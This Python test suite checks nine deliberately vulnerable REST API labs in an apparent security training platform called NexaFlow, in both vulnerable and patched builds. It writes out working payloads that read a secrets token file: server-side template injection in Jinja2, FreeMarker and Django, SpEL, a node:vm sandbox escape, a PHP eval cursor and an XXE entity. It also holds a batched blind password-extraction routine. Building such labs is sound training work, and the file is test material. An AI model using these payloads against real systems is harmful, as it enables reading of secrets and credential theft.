"""REST API labs (REST-01 … REST-09), end to end through NexaFlow's API on the gateway port.

For each lab:
  * vulnerable build: the legitimate call works, the documented exploit request solves the lab (validator);
  * secure build: the same request is blocked, the lab stays unsolved, and the legitimate call still works.
Plus the API surface itself: keys, the OpenAPI documents and the client, XML without DTDs or entities, method
override, the rate limit and batches.
"""
from __future__ import annotations

import base64
import json
import re
import string
import time

import pytest
import requests

from conftest import APP, ERP_KEY_RE, TIMEOUT, TOKEN_RE, App
from test_branding import TRAINING_WORDS

API = APP + "/api"
TOKEN_PATH = "/srv/worker/secrets/node-token"
LAB = {
    "REST-01": "api-rest-quote-notes", "REST-02": "api-rest-partner-message", "REST-03": "api-rest-legacy-statement",
    "REST-04": "api-rest-report-fields", "REST-05": "api-rest-batch-notify", "REST-06": "api-rest-ledger-cursor",
    "REST-07": "api-rest-receipt-override", "REST-08": "api-rest-internal-rules", "REST-09": "api-rest-webhook-transform",
}
KEY_RE = re.compile(r"nfk_[0-9a-f]{32}")
_KEYS: dict[str, str] = {}


def api_key(user: str) -> str:
    """The key NexaFlow shows the account on My account (the way a learner gets it)."""
    if user not in _KEYS:
        page = App(user).get("/account").text
        keys = set(KEY_RE.findall(page))
        assert len(keys) == 1, "no API key on /account"
        _KEYS[user] = keys.pop()
    return _KEYS[user]


class Api:
    def __init__(self, user: str):
        self.s = requests.Session()
        self.s.headers["X-API-Key"] = api_key(user)

    def get(self, path: str, **kw) -> requests.Response:
        return self.s.get(API + path, timeout=TIMEOUT, **kw)

    def post(self, path: str, **kw) -> requests.Response:
        return self.s.post(API + path, timeout=TIMEOUT, **kw)

    def request(self, method: str, path: str, **kw) -> requests.Response:
        return self.s.request(method, API + path, timeout=TIMEOUT, **kw)


@pytest.fixture(scope="module", autouse=True)
def back_to_vulnerable(validator):
    yield
    for lab_id in LAB.values():
        validator.mode(lab_id, "vulnerable")
        validator.reset(lab_id)


def assert_solved(validator, lab_id: str, timeout: float = 20) -> dict:
    state = validator.wait_solved(lab_id, timeout)
    assert state.get("solved"), f"{lab_id} not solved: {state.get('activity')}"
    return state


def assert_unsolved(validator, lab_id: str) -> dict:
    state = validator.settle(lab_id)
    assert not state.get("solved"), f"{lab_id} was solved on the patched build: {state.get('evidence')}"
    return state


# ----------------------------------------------------------------------------- REST-01 quote notes (Jinja2)
QUOTE = {"customer": "KRD-10053", "lines": [{"sku": "KR-1001", "quantity": 50}]}
NOTE_LEGIT = "Delivery from the Leeds hub within five working days."


def _quote(api: Api, text: str) -> requests.Response:
    return api.post("/v2/quotes/preview", json={**QUOTE, "notes": [{"audience": "customer", "text": text},
                                                                    {"audience": "internal", "text": "Margin agreed"}]})


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_rest01_quote_notes(validator, mode):
    lab = LAB["REST-01"]
    a, b = validator.fresh(lab, mode)["challenge"]["operands"]
    api = Api("marcus.lindqvist")
    legit = _quote(api, NOTE_LEGIT)
    assert legit.status_code == 200 and NOTE_LEGIT in legit.json()["html"] and "Margin agreed" not in legit.json()["html"]
    assert legit.json()["quote"]["total"] == 852.0
    wrong = api.post("/v2/quotes/preview", json={**QUOTE, "notes": "{{%d*%d}}" % (a, b)})
    assert wrong.status_code == 400 and wrong.json()["error"]["field"] == "notes"
    r = _quote(api, "{{%d*%d}}" % (a, b))
    assert r.status_code == 200
    if mode == "vulnerable":
        assert str(a * b) in r.json()["html"]
        assert_solved(validator, lab)
    else:
        assert str(a * b) not in r.json()["html"] and "{{%d*%d}}" % (a, b) in r.json()["html"]
        assert_unsolved(validator, lab)


def test_rest01_typing_the_answer_does_not_count(validator):
    lab = LAB["REST-01"]
    a, b = validator.fresh(lab)["challenge"]["operands"]
    assert str(a * b) in _quote(Api("marcus.lindqvist"), f"Reference {a * b}").json()["html"]
    assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- REST-02 partner messages (Twig)
MESSAGE_LEGIT = "Hi {customer.first_name}, invoice {invoice.number} is attached."


def _xml(body: str) -> str:
    return f"<message><template>invoice-issued</template><customer>KRD-10053</customer><body>{body}</body></message>"


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_rest02_partner_message_xml(validator, mode):
    lab = LAB["REST-02"]
    a, b = validator.fresh(lab, mode)["challenge"]["operands"]
    api = Api("tom.becker")
    for kw in ({"json": {"template": "invoice-issued", "customer": "KRD-10053", "body": MESSAGE_LEGIT}},
               {"data": _xml(MESSAGE_LEGIT), "headers": {"Content-Type": "application/xml"}}):
        legit = api.post("/v2/messages/preview", **kw)
        assert legit.status_code == 200 and "{customer.first_name}" not in legit.json()["html"]
        assert "invoice INV-2026-" in legit.json()["html"]
    as_json = api.post("/v2/messages/preview", json={"template": "invoice-issued", "body": "{{ %d*%d }}" % (a, b)})
    assert as_json.status_code == 200 and str(a * b) not in as_json.json()["html"]
    r = api.post("/v2/messages/preview", data=_xml("{{ %d*%d }}" % (a, b)), headers={"Content-Type": "application/xml"})
    assert r.status_code == 200 and r.json()["format"] == "xml"
    if mode == "vulnerable":
        assert str(a * b) in r.json()["html"]
        assert_solved(validator, lab)
    else:
        assert str(a * b) not in r.json()["html"] and "{{ %d*%d }}" % (a, b) in r.json()["html"]
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- REST-03 statement v1 (FreeMarker)
@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_rest03_legacy_statement_footer(validator, mode):
    lab = LAB["REST-03"]
    a, b = validator.fresh(lab, mode)["challenge"]["operands"]
    api = Api("aisha.khan")
    v2 = api.get("/v2/customers/KRD-10053/statement")
    assert v2.status_code == 200 and "STATEMENT" in v2.json()["html"] and v2.json()["invoices"]
    legit = api.get("/v1/customers/KRD-10053/statement", params={"footer": "Questions? Call accounts."})
    assert legit.status_code == 200 and "Questions? Call accounts." in legit.json()["statement_html"]
    assert legit.headers.get("Deprecation") == "true"
    r = api.get("/v1/customers/KRD-10053/statement", params={"footer": "${%d*%d}" % (a, b)})
    assert r.status_code == 200
    if mode == "vulnerable":
        assert str(a * b) in r.json()["statement_html"]
        assert_solved(validator, lab)
    else:
        assert str(a * b) not in r.json()["statement_html"] and "${%d*%d}" % (a, b) in r.json()["statement_html"]
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- REST-04 report fields (Django)
HEADER_LEGIT = "<h1>{{ report.name }}</h1><p>{{ org.name }} &middot; {{ org.settings.timezone }}</p>"
HEADER_EXPLOIT = "{{ org.settings.connectors.erp.credentials.api_key }}"


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_rest04_report_header_fields(validator, mode):
    lab = LAB["REST-04"]
    validator.fresh(lab, mode)
    api = Api("leo.martins")
    default = api.post("/v2/reports/1/render", json={"header": HEADER_EXPLOIT})
    assert default.status_code == 200 and "header_html" not in default.json()
    assert not validator.lab(lab).get("observations"), "the header is rendered only when it is requested"
    legit = api.post("/v2/reports/1/render", params={"fields": "id,name,header_html"}, json={"header": HEADER_LEGIT})
    assert legit.status_code == 200 and "Aged receivables" in legit.json()["header_html"]
    assert "Europe/London" in legit.json()["header_html"]
    r = api.post("/v2/reports/1/render", params={"fields": "id,name,header_html"}, json={"header": HEADER_EXPLOIT})
    assert r.status_code == 200
    if mode == "vulnerable":
        assert ERP_KEY_RE.search(r.json()["header_html"]), r.json()
        assert_solved(validator, lab)
    else:
        assert not ERP_KEY_RE.search(r.text)
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- REST-05 batch checks (blind)
ALPHABET = string.ascii_lowercase + string.digits


def _bit_check(index: int, bit: int) -> dict:
    """Deliverable when bit `bit` of password[index]'s position in a–z0–9 is set: 6 checks per character, so one
    batch of 48 checks recovers all 8 characters."""
    chars = "".join(c for i, c in enumerate(ALPHABET) if i >> bit & 1)
    body = "{%% if tenant.mail_relay.password[%d] in '%s' %%}x{%% endif %%}" % (index, chars)
    return {"id": f"{index}.{bit}", "method": "POST", "path": "/api/v2/notifications/check", "body": {"body": body}}


def _limited(send) -> requests.Response:
    """Send a rate-limited request; when an earlier run used up the key's minute, wait it out once."""
    r = send()
    if r.status_code == 429:
        time.sleep(int(r.headers.get("Retry-After", "60")) + 1)
        r = send()
    return r


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_rest05_batched_blind_extraction(validator, mode):
    lab = LAB["REST-05"]
    validator.fresh(lab, mode)
    api = Api("priya.raman")
    legit = _limited(lambda: api.post("/v2/notifications/check", json={
        "subject": "Approval needed: {{ request.number }}",
        "body": "Hello {{ approver.full_name }}, {{ request.number }} needs your approval."}))
    assert legit.status_code == 200 and legit.json() == {"deliverable": True}
    true = _limited(lambda: api.post("/v2/notifications/check", json={"body": "{% if 7*7 == 49 %}x{% endif %}"}))
    false = _limited(lambda: api.post("/v2/notifications/check", json={"body": "{% if 7*7 == 50 %}x{% endif %}"}))
    assert true.json() == {"deliverable": True} and false.json() == {"deliverable": False}
    batch = _limited(lambda: api.post("/v2/batch", json={"requests": [_bit_check(i, bit) for i in range(8)
                                                                      for bit in range(6)]}))
    assert batch.status_code == 200
    answers = {r["id"]: r for r in batch.json()["responses"]}
    assert len(answers) == 48
    if mode == "vulnerable":
        secret = "".join(ALPHABET[sum(1 << bit for bit in range(6) if answers[f"{i}.{bit}"]["body"]["deliverable"])]
                         for i in range(8))
        assert re.fullmatch(r"[a-z0-9]{8}", secret), secret
        assert not validator.submit(lab, secret="zzzzzzzz").get("accepted")
        assert validator.submit(lab, secret=secret).get("accepted")
        assert_solved(validator, lab)
    else:
        # every question gets the same answer: the template context holds no relay password
        assert len({json.dumps([r["status"], r["body"]], sort_keys=True) for r in answers.values()}) == 1
        assert not validator.submit(lab, secret="zzzzzzzz").get("accepted")
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- REST-06 ledger cursor (PHP eval)
def b64url(state: dict) -> str:
    return base64.urlsafe_b64encode(json.dumps(state).encode()).decode().rstrip("=")


def unb64url(cursor: str) -> dict:
    return json.loads(base64.urlsafe_b64decode(cursor + "=" * (-len(cursor) % 4)))


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_rest06_ledger_cursor(validator, mode):
    lab = LAB["REST-06"]
    validator.fresh(lab, mode)
    api = Api("leo.martins")
    page = api.get("/v2/ledger", params={"limit": 5})
    assert page.status_code == 200 and len(page.json()["rows"]) == 5
    row = page.json()["rows"][0]
    assert abs(row["vat"] - row["amount"] / 6) < 0.01
    state = unb64url(page.json()["next_cursor"])
    assert state == {"after": 5, "columns": {"vat": "round({amount} / 6, 2)"}}
    nxt = api.get("/v2/ledger", params={"limit": 5, "cursor": page.json()["next_cursor"]})
    assert nxt.status_code == 200 and nxt.json()["rows"][0]["invoice_number"] != row["invoice_number"]
    cursor = b64url({"after": 0, "columns": {"vat": f"file_get_contents('{TOKEN_PATH}')"}})
    r = api.get("/v2/ledger", params={"limit": 1, "cursor": cursor})
    if mode == "vulnerable":
        assert r.status_code == 200 and TOKEN_RE.search(str(r.json()["rows"][0]["vat"])), r.text
        assert_solved(validator, lab)
    else:
        assert r.status_code == 422 and r.json()["error"]["code"] == "invalid_column" and not TOKEN_RE.search(r.text)
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- REST-07 receipt drafts (Jinja2)
DRAFT_LEGIT = "<p>Thank you, {{ payment.customer.name }}: {{ payment.amount|money(payment.currency) }} received.</p>"
DRAFT_EXPLOIT = ("{% for c in ().__class__.__base__.__subclasses__() %}{% if c.__name__ == 'catch_warnings' %}"
                 "{{ c()._module.__builtins__['open']('" + TOKEN_PATH + "').read() }}{% endif %}{% endfor %}")
OVERRIDE = {"X-HTTP-Method-Override": "PATCH"}


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_rest07_receipt_method_override(validator, mode):
    lab = LAB["REST-07"]
    validator.fresh(lab, mode)
    api = Api("marcus.lindqvist")
    published = api.get("/v2/receipts/12")
    assert published.status_code == 200 and "PAYMENT RECEIPT" in published.json()["html"]
    blocked = api.request("PATCH", "/v2/receipts/12", json={"template": DRAFT_EXPLOIT})
    assert blocked.status_code == 405 and blocked.headers["Allow"] == "GET, POST"
    assert api.post("/v2/receipts/12", json={"template": DRAFT_LEGIT}).headers["Allow"] == "GET, PATCH"
    legit = api.post("/v2/receipts/12", json={"template": DRAFT_LEGIT}, headers=OVERRIDE)
    assert legit.status_code == 200 and legit.json()["source"] == "draft" and "received." in legit.json()["html"]
    r = api.post("/v2/receipts/12", json={"template": DRAFT_EXPLOIT}, headers=OVERRIDE)
    if mode == "vulnerable":
        assert r.status_code == 200 and TOKEN_RE.search(r.json()["html"]), r.text
        assert_solved(validator, lab)
    else:
        assert r.status_code == 422 and not TOKEN_RE.search(r.text)
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- REST-08 internal rules (SpEL)
CONDITION_LEGIT = "department == 'Customer Success' and amount < 5000"
CONDITION_EXPLOIT = f"T(java.nio.file.Files).readString(T(java.nio.file.Paths).get('{TOKEN_PATH}'))"


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_rest08_undocumented_rule_endpoint(validator, mode):
    lab = LAB["REST-08"]
    validator.fresh(lab, mode)
    doc = requests.get(f"{API}/openapi.json", timeout=TIMEOUT).json()
    # The rule evaluator is in no document; the only documented "rules" path is the intake forms' field rules.
    assert [p for p in doc["paths"] if "rules" in p] == ["/forms/{form_id}/rules"]
    assert not [p for p in doc["paths"] if "internal" in p or "evaluate" in p]
    client = requests.get(f"{APP}/static/js/api-client.js", timeout=TIMEOUT).text
    path = re.search(r'"POST", "(/internal/[a-z/]+)"', client).group(1)
    api = Api("priya.raman")
    legit = api.post(f"/v2{path}", json={"condition": CONDITION_LEGIT, "request": "PR-2026-0002"})
    assert legit.status_code == 200 and legit.json()["matched"] is True
    r = api.post(f"/v2{path}", json={"condition": CONDITION_EXPLOIT, "request": "PR-2026-0002"})
    if mode == "vulnerable":
        assert r.status_code == 200 and TOKEN_RE.search(str(r.json()["value"])), r.text
        assert_solved(validator, lab)
    else:
        assert r.status_code == 422 and not TOKEN_RE.search(r.text)
        assert r.json()["error"]["message"] == "The condition is not valid: unsupported expression."
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- REST-09 webhook transforms (node:vm)
SCRIPT_EXPLOIT = {"type": "script", "source": "this.constructor.constructor('return process')().mainModule"
                                              f".require('fs').readFileSync('{TOKEN_PATH}','utf8')"}


@pytest.mark.parametrize("mode", ["vulnerable", "secure"])
def test_rest09_webhook_transform_object(validator, mode):
    lab = LAB["REST-09"]
    validator.fresh(lab, mode)
    api = Api("priya.raman")
    hooks = {h["name"]: h for h in api.get("/v2/webhooks").json()["webhooks"]}
    assert isinstance(hooks["warehouse-dispatch"]["transform"], dict)
    legit = api.post("/v2/webhooks/erp-sync/test", json={"event": "invoice.paid", "transform": "flat"})
    assert legit.status_code == 200 and legit.json()["request"]["body"]["event"] == "invoice.paid"
    picked = api.post("/v2/webhooks/erp-sync/test", json={"transform": {"type": "pick", "fields": ["invoice_number"]}})
    assert picked.status_code == 200 and list(picked.json()["request"]["body"]["data"]) == ["invoice_number"]
    r = api.post("/v2/webhooks/erp-sync/test", json={"event": "invoice.paid", "transform": SCRIPT_EXPLOIT})
    if mode == "vulnerable":
        assert r.status_code == 200 and TOKEN_RE.search(str(r.json()["request"]["body"])), r.text
        assert_solved(validator, lab)
    else:
        assert r.status_code == 422 and not TOKEN_RE.search(r.text)
        assert_unsolved(validator, lab)


# ----------------------------------------------------------------------------- the API surface
def test_api_requires_a_valid_key():
    for path in ("/v2/me", "/v2/ledger", "/v1/customers/KRD-10053/statement"):
        for headers in ({}, {"X-API-Key": "nfk_" + "0" * 32}, {"Authorization": "Bearer nope"}):
            r = requests.get(API + path, headers=headers, timeout=TIMEOUT)
            assert r.status_code == 401 and r.json()["error"]["code"] == "unauthorized", (path, headers)
    key = api_key("leo.martins")
    assert key in App("leo.martins").get("/developers").text
    r = requests.get(f"{API}/v2/me", headers={"Authorization": f"Bearer {key}"}, timeout=TIMEOUT)
    assert r.status_code == 200 and r.json()["username"] == "leo.martins"


def test_openapi_documents_and_client_read_like_a_product():
    v2 = requests.get(f"{API}/openapi.json", timeout=TIMEOUT)
    v1 = requests.get(f"{API}/v1/openapi.json", timeout=TIMEOUT)
    client = requests.get(f"{APP}/static/js/api-client.js", timeout=TIMEOUT)
    assert v2.status_code == v1.status_code == client.status_code == 200
    assert v2.json()["servers"] == [{"url": "/api/v2"}] and v1.json()["servers"] == [{"url": "/api/v1"}]
    assert "/notifications/check" in v2.json()["paths"] and "/customers/{account}/statement" in v1.json()["paths"]
    developers = App("dana.okafor").get("/developers").text
    for link in ("/api/openapi.json", "/api/v1/openapi.json", "/static/js/api-client.js"):
        assert link in developers
    for text in (v2.text, v1.text, client.text):
        hits = sorted({m.group(0).lower() for m in TRAINING_WORDS.finditer(text)})
        assert not hits, hits


@pytest.mark.parametrize("document", [
    '<?xml version="1.0"?><!DOCTYPE message [<!ENTITY op "4817*2903">]><message><template>invoice-issued'
    "</template><body>{{ &op; }}</body></message>",
    '<!DOCTYPE message [<!ENTITY ext SYSTEM "file:///srv/worker/secrets/node-token">]><message>'
    "<template>invoice-issued</template><body>&ext;</body></message>",
    '<!DOCTYPE message SYSTEM "http://example.com/message.dtd"><message><template>invoice-issued</template></message>',
])
def test_xml_bodies_with_a_dtd_or_entities_are_refused(validator, document):
    lab = LAB["REST-02"]
    before = validator.lab(lab).get("observations") or 0
    r = Api("tom.becker").post("/v2/messages/preview", data=document, headers={"Content-Type": "application/xml"})
    assert r.status_code == 400 and r.json()["error"]["code"] == "invalid_xml"
    assert validator.settle(lab, 1).get("observations", 0) == before, "a refused document reached the renderer"


def test_method_override_is_the_only_way_to_patch():
    api = Api("marcus.lindqvist")
    for method in ("PATCH", "PUT", "DELETE"):
        r = api.request(method, "/v2/receipts/12", json={"template": "x"})
        assert r.status_code == 405 and r.json()["error"]["code"] == "method_not_allowed"
    assert api.post("/v2/receipts/12", json={"template": "x"}, headers={"X-HTTP-Method-Override": "TRACE"}).status_code == 400
    r = api.post("/v2/receipts/12", json={"template": "<b>{{ payment.invoice_number }}</b>"}, headers=OVERRIDE)
    assert r.status_code == 200 and "INV-2026-0013" in r.json()["html"]


def test_single_checks_are_rate_limited_but_a_batch_counts_once():
    api = Api("dana.okafor")
    first = _limited(lambda: api.post("/v2/notifications/check", json={"body": "x"}))
    assert first.status_code == 200 and first.headers["X-RateLimit-Limit"] == "10"
    left = int(first.headers["X-RateLimit-Remaining"])          # 9 on a fresh minute
    statuses = [api.post("/v2/notifications/check", json={"body": "x"}).status_code for _ in range(left + 1)]
    assert statuses == [200] * left + [429]
    r = api.post("/v2/notifications/check", json={"body": "x"})
    assert r.status_code == 429 and int(r.headers["Retry-After"]) > 0 and r.json()["error"]["code"] == "rate_limited"
    batch = _limited(lambda: api.post("/v2/batch", json={"requests": [
        {"id": str(i), "method": "POST", "path": "/api/v2/notifications/check", "body": {"body": "x" * (i % 2)}}
        for i in range(50)]}))
    assert batch.status_code == 200
    assert [r["status"] for r in batch.json()["responses"]] == [400 if i % 2 == 0 else 200 for i in range(50)]
    assert api.post("/v2/batch", json={"requests": [{"method": "GET", "path": "/api/v2/me"}] * 51}).status_code == 400
